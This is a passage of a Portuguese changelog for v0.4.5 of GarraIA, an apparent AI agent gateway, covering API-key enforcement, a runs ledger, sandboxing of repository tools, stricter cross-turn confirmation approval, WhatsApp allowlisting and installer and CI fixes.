env `GARRAIA_GATEWAY_API_KEY` ou `--host 127.0.0.1`. Imagem Docker, compose e
RunPod precisam da env antes de subir a imagem v0.4.5, e Helm e Terraform
ganharam o segredo. `gateway.host`/`gateway.port` do arquivo ficam deprecados,
e o `restart` passa a ler `HOST`/`PORT`. O `garraia config check` roda em todo
`start`, `restart` e `start -d` (#1247): cada achado vai para o log, e so uma
lista fechada recusa o boot (hoje, o TLS pela metade), com a escotilha
`GARRAIA_ALLOW_INVALID_CONFIG=1`.

Com `agent.sandbox.mode: all`, `run_tests`, `git_diff`, `code_review` e
`repo_search` tambem rodam no container, por argv e sem shell (#1225). O ledger
de runs ganha retencao (`runs.retention_days`, default 0 = nunca apaga),
`GET /api/runs` e `garraia runs list` (#1227). As crates mortas `garraia-tools`
e `garraia-runtime` saem, e o workspace fica com 22 crates (#1226). O detector
de loop avisa o modelo uma vez antes de abortar (#1295), e o
`garraia max-power --goal` passa a rodar, inclusive offline (#1228). Do smoke
de instalacao limpa da v0.4.4 vieram: o `install.sh` nao tenta mais o wizard
sem terminal em container e CI (#1369); o `garraia start -d` abre o
`garraia.log` em append em vez de apaga-lo, e `garraia status | head` sai em
silencio em vez de panico (#1371); sessoes REST sobrevivem ao restart do
gateway (#1372); e a chave de um provider so vai para o endpoint da propria
entrada `llm:` (#1370). Na infraestrutura, o `freeze-baseline.py` ganha um
re-baseline auditado do Quality Ratchet, usado logo antes da tag para que o
ratchet deixe de repetir a deriva de meses em todo PR (#1254), PR sem fragmento em
`changelog.d/` fica vermelho, o Swagger UI entra vendored, e a release volta a
subir o AppImage aarch64 da CLI.

### Added
- **`GET /api/runs` le o ledger de runs pelo gateway (#1227).** Somente
  leitura, com `status` filtrado no SQL (valor desconhecido e `400` de corpo
  constante) e `limit` preso em `[1, 200]`. Os instantes saem em UTC ISO 8601
  com `Z` e o conteudo sai so como previa de ate 120 caracteres, com segredo
  de formato conhecido redigido e caractere de controle trocado; o trecho
  completo do ledger nao sai por HTTP. O acesso e mais estrito que o resto de
  `/api/*`: com `gateway.api_key` exige o bearer; sem chave, so responde a
  peer loopback com `Host` de loopback (LAN recebe `503`, DNS rebinding
  recebe `403`, mesmo sem `Origin`, e pedido com cabecalho de proxy reverso
  como `X-Forwarded-For` recebe `503` — atras de proxy, configure a chave). Os leitores de instante e de previa
  passaram para o `garraia-db`, compartilhados com `garraia runs list`, que
  agora explica que run `interrupted` de tarefa agendada e reexecutado
  sozinho pelo scheduler — por isso nao ha `runs resume`.
- **Retencao do ledger de runs com `runs.retention_days` (#1227).** A tabela
  `agent_runs` ganhava uma linha por run agendado e nada a encurtava. A nova
  secao de topo `runs.retention_days` liga uma varredura no gateway (no boot e
  a cada 24 horas) que apaga runs terminais mais velhos que a janela. O
  default e `0` = nunca apaga, entao uma atualizacao nao remove historico;
  desligada, o gateway avisa uma vez no boot quantos runs existem. Run
  `running` nunca e apagado, qualquer que seja a idade, e instante ilegivel
  tambem fica. A chave e de topo porque `agents` e um mapa de agentes
  nomeados. `garraia config check` recusa valor acima de 3650, e o log da
  varredura leva so contagem, nunca conteudo do run.
- **`garraia runs list` le o ledger de runs de agente (#1227).** A tabela
  `agent_runs` ja era povoada pelo scheduler do gateway e ja marcava
  `interrupted` na subida depois de uma queda, mas nao havia como olhar para
  ela sem abrir o SQLite na mao. O comando abre o mesmo `sessions.db` sem
  falar com o gateway — igual ao `garraia logs` —, entao ele responde "o que
  estava em voo?" justamente quando o gateway esta fora. `--status`
  (`running`, `done`, `error`, `cancelled`, `interrupted`) filtra no SQL,
  `--limit` corta a janela (padrao 50) e `--json` devolve um array com chaves
  estaveis e instantes em UTC ISO 8601 com `Z`. Ledger vazio nao e erro: sai
  0 com uma linha amigavel (ou `[]`). **A listagem nao cria o arquivo** — numa
  instalacao que nunca rodou nada ela sai 0 e deixa o disco como estava, sem
  um `sessions.db` vazio como efeito colateral de uma leitura — e tampouco
  escreve no ledger existente: converter `running` residual em `interrupted`
  continua sendo do hook de subida. Campo vindo do banco e higienizado antes
  de chegar ao terminal (controle de terminal vira `U+FFFD`) e os trechos de
  provider saem redigidos no `--json`.
- **PR sem fragmento em `changelog.d/` fica vermelho (#1228).** O job de
  fragmentos do CI validava so o formato do que existia; um PR que nao
  escrevia fragmento nenhum passava, e como as notas de release saem do
  CHANGELOG.md o silencio so aparecia no dia da release. O novo workflow
  `Changelog presence` exige que o PR adicione ou edite um
  `changelog.d/<secao>/<nome>.md` de secao valida. Isentos: a label
  `no-changelog` (aplicar ou tirar reexecuta o check), o dependabot, branches
  `release/vX.Y.Z` abertas deste repositorio (de fork o nome da branch nao
  isenta, porque quem escolhe e o autor) e eventos fora de `pull_request`.
  Roda em `pull_request` com `contents: read`, sem segredo, sem ler titulo
  nem corpo do PR, e le os arquivos do proprio merge commit com `git diff -z`,
  para que fragmento com acento no nome nao saia entre aspas e deixe de
  contar.
- **O runtime passa a suportar a retomada de um pedido de confirmacao entre
  turnos (#1343).** Ate aqui um "sim" dado no
  turno seguinte nunca aprovava nada nos canais de producao: a aprovacao
  GAR-187 so e lida do historico, e gateway, CLI e API compativel com OpenAI
  guardam o historico como texto puro, entao o resultado de ferramenta com o
  marcador nunca volta e a ferramenta pede confirmacao para sempre. Esta
  fatia so traz o mecanismo: quando o turno traz
  `ExecContext::approval_scope` (canal, sessao e um remetente derivado pelo
  servidor), o `AgentRuntime` grava em memoria o nome da ferramenta e a
  impressao digital HMAC do pedido, e o proximo turno aprova so se a mensagem
  for exatamente uma palavra de aprovacao, do mesmo remetente, na mesma sessao
  e no mesmo canal, dentro de 5 minutos. A aprovacao vale para um unico turno
  (o registro e consumido na leitura), e nao para uma unica execucao: dentro
  desse turno, chamadas identicas ao pedido aprovado rodam, como no caminho
  pelo historico. Qualquer outra mensagem na sessao encerra o pedido (a regra
  do #1340, inclusive em grupo), marcador copiado ou forjado no historico
  deixa de pesar, e reiniciar o processo continua cancelando tudo, porque a
  chave do HMAC vive so na memoria. O assunto cru (o comando do bash) nunca e
  guardado. Caminho sem escopo continua exatamente como antes. Quais canais
  aderem, e com qual remetente, esta na entrada de `Fixed` do #1343.

### Changed
- **Com `agent.sandbox.mode: all`, a imagem do sandbox precisa da toolchain das tools de repositorio (#1225).**
  `run_tests`, `git_diff`, `code_review` e `repo_search` rodam no container.
  A imagem default (`debian:bookworm-slim`) so tem `grep`: `repo_search` cai
  para ele dentro do container, e `run_tests`/`git_diff`/`code_review`
  respondem que o programa nao existe na imagem (so quando o proprio runtime
  diz isso no stderr: um exit 127 do script de teste devolve a saida real da
  suite). Para migrar, aponte
  `agent.sandbox.image` para uma imagem com `git`/`cargo`/`rg`, ou liste a
  tool em `agent.sandbox.elevated` para ela seguir no host. `mode: off` (o
  default) nao muda nada. O aviso de subida e o `garraia config check`
  deixaram de dizer que essas tools rodam no host.
- **O snapshot de capacidades do `garraia max-power` passa a anunciar o
  `tool_program` (#1226).** A lista estatica de tools do snapshot nao tinha a
  ferramenta intrinseca que o runtime ja expoe nos modos `auto`, `code` e
  `ask`, e o teste que devia fixa-la so comparava o tamanho da lista com ele
  mesmo. Agora o teste fixa a lista inteira, em ordem. As tools `device_*` e
  `schedule_*` continuam fora de proposito: so existem em algumas instalacoes.
  Em `docs/src/modes.md` fica registrada a decisao de nao incluir
  `tool_program` na whitelist dos perfis nativos `search`, `architect`,
  `debug`, `orchestrator`, `review` e `edit`; um perfil customizado pode
  liga-la.
- **Cobertura e Quality Ratchet editam um comentario so por PR (#1228).** Os
  dois postavam um comentario novo a cada push, e num PR com dez pushes a
  conversa de review sumia no meio de vinte relatorios quase iguais. Agora
  `scripts/ci/upsert_pr_comment.py` edita no lugar o comentario achado pelo
  marcador **e** pelo autor `github-actions[bot]` — um comentario humano que
  cite o marcador nunca e sobrescrito. O comentario de cobertura encolheu para
  a linha TOTAL e o link do run; a tabela por arquivo vai para o job summary.
  Permissoes, gatilhos e a guarda de fork continuam os mesmos.
- **O Swagger UI do gateway entra pela feature `vendored`, sem download no
  build (#1228).** O build.rs do `utoipa-swagger-ui` baixava o zip do Swagger UI
  do GitHub a cada build limpo, o que quebrava build offline e punha um download
  sem pino de conteudo na cadeia de build (o CI contornava com um cache e
  `SWAGGER_UI_DOWNLOAD_URL=file://`). Agora o zip vem da crate
  `utoipa-swagger-ui-vendored` (mesma versao 5.17.14, MIT OR Apache-2.0), e a
  build-dependency `reqwest` que so servia para baixar sai. A rota `/docs`
  continua igual. Um teste prende a feature no manifesto e confere que a pagina
  embutida e servida. A action `swagger-ui-cache` do CI fica uma release como
  vestigial: o download dela virou best-effort (avisa em vez de abortar o job),
  entao uma queda do GitHub nao derruba mais uma release por um zip que nada le.
- **O `garraia config check` passa a rodar em todo boot (#1247).** `garraia
  start`, `garraia restart` e `garraia start -d` rodam o mesmo `run_check` do
  comando, uma vez, antes do fork, do PID file e do stop do daemon atual. Cada
  `Error` sai no log uma vez em nivel de erro e cada `Warning` em nivel de
  aviso, com um resumo apontando para `garraia config check`; no `start -d` as
  mesmas linhas vao para o stderr do terminal antes do fork, porque depois
  dele o log e invisivel. Antes, uma config com `Error` subia em silencio, e o
  check so valia para quem lembrasse de roda-lo. Recusar o boot fica restrito
  a uma lista fechada de achados que falham abertos (hoje so o TLS pela
  metade): todo outro `Error`, como uma entrada `llm` sem chave, e dito mas
  nao derruba instalacoes que funcionam hoje. Os achados de
  `gateway.host`/`gateway.port` nao se repetem no boot: quem julga o bind e a
  recusa do #1261, sobre o endereco real. Migracao: quem precisa subir apesar
  de um achado bloqueante usa `GARRAIA_ALLOW_INVALID_CONFIG=1` (exatamente
  `1`; outro valor conta como ausente), e o achado segue logado como erro; o
  `garraia config check` lista a escotilha em `env_vars_detected` quando ela
  esta no ambiente. A
  retencao da memoria com `interval_hours` ou `max_age_days` fora da faixa nao
  derruba mais o worker com panic de `interval(0)` nem apaga por um corte que
  ninguem pediu: a varredura nao sobe, com `error!` no log.
- **`freeze-baseline.py` ganha um re-baseline auditado:
  `--adopt-current-file-metrics --reason '#NNN'` (#1254).** Ate aqui a
  ferramenta so sabia apertar o ratchet: com o baseline de 2026-05-05 muito
  atras do main, qualquer proposta saia igual ao baseline velho, e a unica
  saida seria editar `.quality/baseline.json` a mao, o que e proibido. A flag
  adota do `current-metrics.json` apenas as metricas de tamanho de arquivo;
  audit, cobertura e clippy continuam no ratchet estrito e `audit.critical`
  segue 0. O `--reason` tem de citar uma issue, o arquivo gerado registra
  `adopted_reason`, `source_git_sha` e `source_collected_at` para qualquer um
  reproduzir, e a flag recusa `--seed` e um `--out` que aponte para o baseline:
  continua escrevendo so o `baseline.proposed.json`. Sem a flag, nada muda.
- **O Quality Ratchet volta a comparar contra o estado real do codigo
  (#1254).** O baseline estava congelado em 2026-05-05 (maior arquivo com
  3240 linhas, 334 arquivos `.rs`) e todo PR recebia as mesmas quatro
  "regressoes", que eram deriva de meses e nao culpa de ninguem. O
  `freeze-baseline.py --adopt-current-file-metrics --reason '#1254'` foi
  rodado no SHA de `main` logo antes da tag e o `baseline.json` e o arquivo
  que ele gerou, sem edicao: so as metricas de tamanho de arquivo mudaram
  (hoje 608 arquivos, maior com 10513 linhas); auditoria, cobertura e clippy
  seguem a catraca estrita, e `audit.critical` continua 0. O teto de
  `thresholds.toml` (3500 linhas) nao subiu. Os 16 arquivos acima de 2500
  linhas ficam registrados como divida aceita no `.quality/README.md`, com o
  comando que reproduz o baseline.
- **`gateway.host`/`gateway.port` do arquivo ficam deprecados, e `restart` le `HOST`/`PORT` (#1261).**
  As duas chaves nunca alimentaram o bind (`garraia start` liga em flag >
  `HOST`/`PORT` > `127.0.0.1:3888`), mas o wizard escrevia `0.0.0.0` nelas e
  os comandos cliente as liam como "onde esta o meu gateway". Agora: o
  `garraia init` para de escreve-las e as remove num re-run; os
  `docs/deployment/config.*.yml` nao as trazem mais; `status`, `stop`,
  `doctor` e `admin` usam o mesmo endereco do `start` (com `0.0.0.0`/`::`
  trocados por loopback); o Web Console mostra o bind como somente-leitura,
  com origem `runtime`; e o `config check` as reporta como Warning de
  deprecacao quando diferem do bind efetivo. `garraia restart` ganhou
  `env = "HOST"`/`"PORT"` como o `start` — antes, reiniciar um daemon de
  RunPod religava em loopback em silencio. As chaves seguem no schema (o
  arquivo antigo continua parseando); remove-las de vez fica para um release
  com quebra, porque hoje so trocaria um aviso util por um no-op silencioso.
- **O detector de loop de ferramenta avisa o modelo uma vez antes de abortar
  o turno (#1295).** Na primeira vez que uma tarefa repete a mesma chamada
  (mesma ferramenta, mesmos argumentos) tres vezes seguidas, a terceira
  continua sem rodar, mas o turno nao morre mais: o modelo recebe no lugar do
  resultado uma observacao corretiva com o nome da ferramenta, a contagem e o
  resumo redigido do input repetido, pedindo que leia o erro anterior e mude
  de abordagem. Qualquer deteccao seguinte na mesma tarefa, do mesmo loop ou
  de outro, aborta como antes, com a mensagem do #1318, e a chamada avisada
  aborta tambem na proxima vez que voltar na tarefa, mesmo com outra chamada
  no meio ou depois do reset do teto por turno. A chamada barrada, avisada
  ou abortada, nunca roda: antes do aviso a chamada em loop roda no maximo
  duas vezes seguidas (a mesma janela de tres chamadas de antes), depois
  dele nao roda mais na tarefa, e o resto segue limitado por
  `max_per_turn`/`max_per_task`. O custo extra e no maximo uma volta de
  LLM. O aviso so e rearmado por uma mensagem nova do usuario, nunca pelo
  reset do teto por turno, e nao ha chave de config para desliga-lo. Dentro de `tool_program` (e no
  programa que falha antes do primeiro passo) vale a mesma cadencia, com o
  motivo rotulado como loop e nao como gate. A chamada barrada, avisada ou
  abortada, agora emite o par `tool_started`/`tool_finished` com
  `success=false` e o veredito, entao aparece no `/tool` do `garraia chat` ao
  lado das chamadas identicas anteriores e do erro original. O sub-item de
  "diff dos payloads" fica sem codigo: a assinatura e nome mais hash dos
  argumentos, entao um loop detectado tem payloads identicos por definicao.

### Removed
- **As crates mortas `garraia-tools` e `garraia-runtime` saem do workspace
  (#1226).** Nenhum caminho alcancavel as usava: o unico consumidor era codigo
  do gateway que nunca foi roteado (`runtime_handler.rs` e o campo
  `RuntimeSettings` do `AppState`, sem chamador). Elas carregavam um segundo
  executor com limites diferentes do `ExecutionBudget` real, o
  `ToolRegistry::execute_program` ja marcado `deprecated` e uma segunda
  `RepoSearchTool`/`ListDirTool` sem jail, um risco latente se alguem a
  ligasse. Nenhum binario, rota, chave de config ou asset de release muda.
  O workspace passa de 24 para 22 crates.

### Fixed
- **`garraia whatsapp --help` e `garraia memory add --help` param de exibir
  notas de implementacao (#1228).** O clap publica o doc comment inteiro no
  `--help`, e os dois comandos mostravam ao usuario a justificativa interna
  (o `#[command(name)]`, o nome do teste que o prende, o historico do
  `memory add`). As notas viraram comentario comum, a ajuda do `whatsapp`
  passa a citar `garraia init` em vez do alias, e um teste renderiza a ajuda
  longa de todos os comandos e falha se uma nota assim voltar.
- **Erro lendo a resposta de um provider OpenAI-compativel passa a dizer a
  causa, e o `garraia max-power` passa a gravar no `garraia.log` (#1228).** O
  dogfood parou numa etapa com `failed to read response body: error decoding
  response body`: o reqwest da esse mesmo rotulo para qualquer falha lendo o
  corpo (conexao fechada no meio, corpo truncado) e guarda a causa real em
  `source()`, que o texto descartava. A mensagem agora desce a cadeia de
  causas. E o `max-power` nao inicializava o tracing, entao o pipeline nao
  deixava rastro no log; agora deixa, como os outros comandos.
- **`garraia max-power` para de anunciar como futura a execucao que ja existe
  (#1228).** A ajuda dizia que a execucao do pipeline "lands in
  GAR-495..GAR-501", mas ela existe desde o PR #1218: com provider padrao
  resolvido cada etapa e uma chamada ao LLM, e sem ele a execucao e
  deterministica (offline) — a linha `execution:` da saida diz qual rodou. O
  exemplo do menu e a dica do `garraia runs list` sem ledger passam a nomear o
  binario em execucao em vez do alias fixo `garra`, que nao existe numa
  maquina com so o `garraia` (imagem Docker, `cargo install`).
- **`garraia max-power` sem provider utilizavel roda offline, como a ajuda
  promete, em vez de parar na primeira etapa (#1228).** Numa instalacao sem
  provider configurado o comando dizia `execution: provider-backed` e morria
  com `ollama error status: 404 Not Found`: o palpite final da deteccao
  (Ollama com o modelo padrao) era tomado como provider, entao o caminho
  offline nunca rodava. Agora, sem nada alcancavel, com o Ollama sem o modelo
  ou sem conseguir listar os modelos, o pipeline roda deterministico e diz o
  que fazer (`ollama pull <modelo>` ou `garraia init`). O erro de status do
  Ollama passa a trazer o motivo que o servidor mandou (por exemplo
  `model 'qwen3.8:latest' not found`), a dica de cada etapa offline nomeia o
  binario em execucao em vez do alias `garra`, e uma etapa que falha fica
  registrada no `garraia.log`.
- **`garraia max-power --goal` para de abortar com "Cannot start a runtime
  from within a runtime" (#1228).** O comando ja roda dentro do runtime tokio
  da CLI, mas `max_power.rs` e `AgentTeam::run` criavam um runtime proprio e
  chamavam `block_on` por dentro, o que o tokio recusa com panic antes da
  primeira etapa. Com provider configurado ou sem ele (execucao offline), o
  goal agora roda de ponta a ponta: a cadeia inteira ficou `async` e usa o
  runtime da CLI. Um teste varre `max_power.rs` e `team.rs` e falha se algum
  deles voltar a montar runtime ou a bloquear fora dos testes.
- **A aprovacao de um pedido de confirmacao nao sobrevive a uma mensagem
  humana no meio (#1340).** `detect_confirmation_approval` aceitava o pedido
  mais recente em qualquer ponto das ultimas 6 mensagens, e a janela dizia so
  "recente". Na pratica: o turno 1 pausava pedindo para apagar uma pasta, o
  humano respondia "nao", o modelo perguntava outra coisa em texto, e um "ok"
  dado a ESSA pergunta ainda aprovava o apagamento. Agora o marcador so vale
  quando o historico termina no resultado pausado, com no maximo a narracao do
  assistente depois dele — a forma da retomada GAR-187 em todo canal. Uma
  mensagem humana entre o pedido e o "ok" encerra o pedido, e um resultado de
  ferramenta posterior sem marcador tambem, sem depender de o turno humano
  estar no historico (no caminho compativel com a OpenAI ele vem do corpo do
  request). A ordem dentro de cada mensagem e a neutralizacao de marcador em
  saida de ferramenta, das #1339 e #1226, seguem como estavam.
- **O "sim" a um pedido de confirmacao volta a aprovar em todo canal com um
  humano do outro lado (#1343).** Quando uma ferramenta pedia confirmacao (um
  comando arriscado do `bash` com `agent.tool_confirmation_enabled`, um
  `device_execute` R3/R4), o turno pausava e o "sim" da mensagem seguinte nao
  aprovava nada: o gateway, a CLI e a API compativel com OpenAI guardam o
  historico como texto, o pedido pausado nao voltava, e a ferramenta
  perguntava de novo para sempre. Agora o pedido fica guardado em memoria e o
  "sim" (a mensagem inteira) aprova o pedido para o turno seguinte, uma vez,
  dentro de 5 minutos, so se vier do mesmo remetente, na mesma sessao e no
  mesmo canal: a mesma conexao no Web Console e no desktop; em
  `/v1/chat/completions`, o dono com o mesmo `Authorization` e a mesma
  `X-Session-Id` nos dois requests (sem `X-Session-Id` cada request e uma
  sessao nova e o "sim" nao retoma; vale com e sem `"stream": true`); o `sub`
  do JWT no app mobile; o id do usuario na plataforma no Telegram, Discord,
  Slack, WhatsApp, Matrix, IRC, Signal, LINE, Teams, Google Chat, iMessage e
  no WhatsApp pessoal; e o terminal no `garraia chat`. Em grupo, o "sim" de
  outro membro nao aprova e encerra o pedido. Qualquer mensagem no meio
  encerra o pedido, um segundo "sim" pausa de novo, e reiniciar o gateway
  cancela os pendentes. A2A, OpenClaw, `POST /api/sessions/{id}/messages`, a
  resposta do agente no chat do workspace, as tarefas agendadas, `garraia ask`
  e o `garra_agent` do `garraia mcp-server` continuam sem retomada, de
  proposito: ali a pausa segue terminal.
- **A release passa a subir o AppImage aarch64 da CLI (#1344).** O `release.yml`
  copiava `garraia-linux-aarch64.AppImage` para `release/` e o `SHA256SUMS`
  o listava, mas a lista `files:` do upload nunca teve a linha dele: na
  v0.4.4, primeira release a produzir o arquivo, so o `.sha256` subiu (pelo
  glob) e o asset foi anexado a mao depois, com o hash conferido contra o
  `SHA256SUMS`. A linha entrou, e `scripts/release/check_files.py` — que le o
  workflow e exige que todo nome copiado para `release/` case com um padrao
  do upload — roda no CI de todo PR, com testes proprios.
- **WhatsApp pessoal: o `link` passa a perguntar quem pode falar com o GarraIA, e autorizar ou revogar vale sem reiniciar (#1345).**
  Depois do QR, o `garraia whatsapp link` deixava `allow` e `owners` vazios e
  dizia "pronto para receber mensagens": o portao do gateway (fail-closed, o
  que continua certo) descartava toda mensagem em silencio. Agora o `link`
  pede o numero autorizado com o codigo do pais (normalizado como o gateway
  compara; so os 4 ultimos digitos na tela; aviso quando e o proprio celular
  vinculado, cujas mensagens sao ignoradas) e so diz "pronto" com alguem
  autorizado. O novo `garraia whatsapp allow <numero> [--owner] [--yes]`
  autoriza sem terminal, sem mudar outro valor da config (o arquivo e
  reescrito: comentarios nao ficam) e sem ligar o canal (exit 65 para numero
  invalido, 64 para `--owner` fora de `isolated-pod` ou num pipe sem
  `--yes`); dono so e oferecido em `isolated-pod`, com default nao. O numero
  exige `+` e codigo do pais (6 a 15 digitos, a faixa da ponte), e
  `<id>@lid` tambem e aceito. O gateway rele `allow`/`owners`/`enabled` da
  config viva a cada mensagem quando vigia o `config.yml`: entrar, sair e
  perder o piso de dono valem na mensagem seguinte, e `enabled: false`
  recusa todo mundo, codigo de pareamento incluso. Quem pareou por codigo e
  estava no `allow` perde os dois ao sair da lista; quem so pareou segue ate
  o restart, e um `config.yml` que nao parseia mantem a lista anterior.
  Celular brasileiro com e sem o nono digito casa como o mesmo numero. A
  ponte passa a entregar o numero de remetente `@lid` quando o servidor o
  manda (`remoteJidAlt`/`participantAlt` do Baileys 7); sem ele o portao
  compara o LID, e `status` e `/api/diagnostics` contam essas recusas.
  `status`, `/api/diagnostics` (`whatsapp.linked` vira `warning`, tambem com
  a ponte conectada e o canal desligado na config viva) e o log de boot
  avisam quando ninguem esta autorizado. Estranhos continuam recusados em
  silencio e nao ha auto-claim.
- **O MCP `filesystem` deixa de ficar preso num cache do npx corrompido e para de
  inundar o log (#1346).** A provisao de instalacao nova agora fixa
  `@modelcontextprotocol/server-filesystem@2026.8.31` (testada com handshake em
  node 20 e 22; o mesmo valor vale para o template do admin e o marketplace) em
  vez de baixar o build mais novo do registry a cada cache frio (so o pacote de
  topo: as dependencias dele seguem os ranges semver publicados); um `mcp.json`
  existente nunca e reescrito, e o novo check `mcp.filesystem_pinned` do
  `/api/diagnostics` avisa quem ficou sem versao (dist-tag como `@latest` e
  range como `@^1` contam como sem versao) com os `args` exatos para colar.
  O stderr do processo filho passa a ser capturado (so em `debug`), e um
  `ERR_MODULE_NOT_FOUND` dentro de `<cache npm>/_npx/<16 hex>/` apaga so aquela
  entrada e tenta de novo uma vez: comando `npx`, do stderr so o hash da
  entrada (o diretorio e remontado a partir do cache que o proprio gateway deu
  ao filho, o que tambem cobre perfil com espaco no nome), caminho canonico,
  nunca symlink, `package.json` do pacote configurado, uma vez por servidor por
  processo. Esgotados os
  `max_restarts`, o erro sai uma unica vez em vez de a cada 30 s. O
  `/api/mcp/health` passa a listar servidores que falharam no boot (antes
  respondia `no_mcp_configured`), com `status`, `cause` e `last_error` (que
  nunca leva caminho; em servidor HTTP reflete a ultima tentativa e some quando
  ele reconecta), e o check `mcp.servers` do diagnostico traz o proximo passo
  por causa, nomeando o diretorio so quando o gateway o validou.
- **`garra_status` passa a chegar ao modelo nos modos restritos, com a
  instrucao de consulta-lo antes de negar uma integracao (#1347, fatia 1).**
  Com o `whatsapp_linked` conectado, o Garra respondia "nao tenho acesso ao
  WhatsApp": o piso do canal e o modo `search`, cuja allowlist nao tinha
  `garra_status`, e o runtime tira da lista tudo que o modo nao permite; alem
  disso o prompt do modo substitui a persona, o unico lugar que mandava usar
  a tool. Agora `garra_status` (leitura R0 do proprio runtime, sem I/O nem
  rede) entra na allowlist de `search`, `architect`, `debug`,
  `orchestrator`, `review` e `edit` — `denied` num modo customizado continua
  tirando-a —, e o `AgentRuntime` acrescenta ao prompt de sistema que venceu,
  depois dele e sem substitui-lo, uma linha pedindo que o modelo chame
  `garra_status` antes de dizer que nao tem acesso a um canal ou integracao:
  um canal presente na lista `channels` do relatorio esta conectado, um
  campo `status` por canal (quando existir) so conta como conectado em
  `active`, e um canal ausente da lista nao basta para negar o acesso. A
  linha nao fala de ferramentas, porque a lista oferecida no turno e a
  fonte de verdade delas, e o `tools` do relatorio do `garra_status` passa
  a trazer so as ferramentas que o portao do turno libera, e nao mais toda
  tool registrada: no piso `search` o relatorio nao lista mais `bash` nem
  `file_write`, que o turno nega. A linha so entra quando a tool esta entre
  as oferecidas no turno, entao a CLI (`garraia chat`/`garraia ask`, que nao
  registram a tool) nunca a recebe. O sintoma do WhatsApp nao some so com
  esta fatia: o relatorio ainda nao enxerga o `whatsapp_linked` nem os
  canais push, e isso fica para a fatia do gateway.
- **`garra_status` enxerga o `whatsapp_linked` e os canais push, com o mesmo
  status do `/api/channels` (#1347, fatias 2 e 3).** O relatorio lia so o
  `ChannelRegistry`, onde o `whatsapp_linked` (supervisionado a parte) e os
  canais push (WhatsApp Cloud, Teams, LINE, Google Chat) nunca entram, entao
  o Garra conectado ao WhatsApp respondia que nao tinha acesso ao WhatsApp
  mesmo depois da fatia 1. A tabela de canais e a regra de status sairam do
  `router.rs` para um modulo compartilhado, e o `/api/channels` e o
  `garra_status` chamam a mesma funcao: cada item de `channels` agora traz
  `id`, `name` e `status` (`active` / `offline`). No relatorio so entram
  canais de mensagens que o operador ligou na config: numa instalacao nova a
  lista vem vazia (antes vinham oito `offline`, que o modelo repetia como
  "configurado e fora do ar"), e um canal ligado e caido sai `offline`
  mesmo quando nao precisa de segredo; o `/api/channels` mantem a regra
  dele. Web chat, API, CLI e MCP nunca entram na lista. O relatorio ganha
  `execution_profile` (`standard` / `isolated-pod`), `mcp_servers` (so nome,
  `connected` e contagem de ferramentas, nunca comando, env ou erro) e
  `session.channel`, e o `session.id` sai sempre mascarado nos 4 ultimos
  digitos (no WhatsApp ele e o numero de telefone inteiro). Num turno de
  portao restrito (o piso `search` do WhatsApp) ou numa sessao que nao e
  provadamente do operador, o relatorio retem o que e do operador
  (`working_dir`, `project_id`, a lista `providers`, os nomes dos servidores
  MCP e a versao exata, que cai para `major.minor`) e lista o que reteve
  em `withheld`, para o modelo nao confundir "retido" com "nao ha". Quem
  fala na sessao sai do que os pontos de entrada gravam (a superficie de
  cada turno, que so acumula, e as fontes de `chat_session_keys`), e nao do
  prefixo do id: a sessao do Telegram resolvida por UUID nao tem prefixo e
  passava por local. So web chat, API, VS Code e Desktop (e, sem chegar ao gateway
  hoje, `cli` e `mcp`) contam como do operador, e so com a porta fechada (loopback ou `gateway.api_key`); sessao
  desconhecida, app mobile (conta aberta em `/auth/register`), A2A e gateway
  exposto pelo opt-out sem chave ficam restritos. A tool passa a ser
  registrada depois de montar os canais push e antes do primeiro canal pull
  conectar, e guarda so as contagens dos push (guardar os canais fecharia um
  ciclo de `Arc` com o estado do gateway). A instrucao do runtime acompanha
  o formato novo: um canal de mensagens ausente da lista nao esta ligado, a
  ausencia de web chat, API, CLI e MCP nao diz nada, e a superficie da
  conversa esta em `session.channel`. Um teste ponta a ponta pergunta "voce
  tem acesso ao WhatsApp?" pela ponte de teste e pelo piso do canal e recebe
  "sim" com o canal conectado e "nao" sem ele ou com a ponte caida.
- **O turno em streaming aplica o prompt do modo, e a persona padrao nao
  manda mais o modelo chamar `garra_status` (#1347).** O caminho de
  streaming do `AgentRuntime` montava o prompt de sistema so com override,
  prompt do runtime e persona, ignorando o `system_prompt_template` e o
  `max_tokens` do modo que o caminho batch (`process_message_with_agent_config`)
  ja aplicava: o mesmo turno no piso `search` recebia prompts diferentes
  conforme o ramo. Agora os dois montam o mesmo pedido: o prompt com a mesma
  precedencia (chamador > modo > runtime > persona) e o mesmo `max_tokens`
  (chamador > runtime > modo), e um teste prende que os dois ramos mandam o
  mesmo prompt, `max_tokens` e `temperature` num modo customizado. A
  `temperature` do modo continua fora dos dois ramos, e de proposito nesta
  versao: so o `process_message_impl` a manda, e ele so roda pelo heartbeat,
  que nunca tem modo, entao na pratica nenhum turno manda a `temperature`
  de um modo. Passar a manda-la mudaria o pedido de todo turno com modo,
  porque os embutidos declaram de 0.3 a 0.7, e isso fica para quando o
  provider souber omitir o parametro nos modelos que o recusam;
  `docs/src/modes.md` registra o limite.
  A persona padrao (PT e
  EN) citava `garra_status` pelo nome, e ela vale tambem em `garraia chat` e
  `garraia ask`, que nunca registram essa ferramenta; a linha ficou neutra
  ("use as ferramentas disponiveis nesta conversa"), e a instrucao de
  consultar `garra_status` continua vindo do runtime, so quando a
  ferramenta esta entre as oferecidas no turno.
- **O erro do `garraia whatsapp link` quando o bridge morre antes de
  conectar volta a trazer as ultimas linhas do stderr do Node (#1368).** A cauda so
  era lida com o que a task do stderr ja tinha encaminhado; com o filho
  recem-terminado, a ultima linha, justamente a que explica o erro, ainda
  estava no pipe, e a mensagem saia so com "o bridge encerrou (codigo 1)
  antes de conectar". O CI de cobertura pegou a corrida em `main`. Agora,
  quando o filho ja saiu, o erro espera o fim do stderr por ate 2 s antes de
  montar a cauda, que continua redigida.
- **`install.sh` deixa de tentar o wizard sem terminal em container e CI (#1369).**
  O teste era `[ -r /dev/tty ]`, que so le os bits de permissao; o `/dev/tty`
  e `crw-rw-rw-` em qualquer Linux, inclusive num container ou runner sem
  terminal de controle, onde abrir o dispositivo falha com ENXIO. O smoke de
  instalacao limpa da v0.4.4 imprimia `main: line 631: /dev/tty: No such
  device or address` e depois "Wizard exited non-zero" para um wizard que
  nem chegou a rodar. O `has_usable_tty` agora abre o `/dev/tty` de verdade
  (so leitura, dentro de um subshell, com `-c` exigindo dispositivo de
  caractere), e sem terminal o instalador segue o caminho nao interativo
  documentado sem linha de erro. Um `CI` nao vazio tambem conta como sem
  terminal, como o `Test-InteractiveSession` do `install.ps1` ja fazia
  (regra 16): um job de CI com pty nao tem ninguem para digitar. O
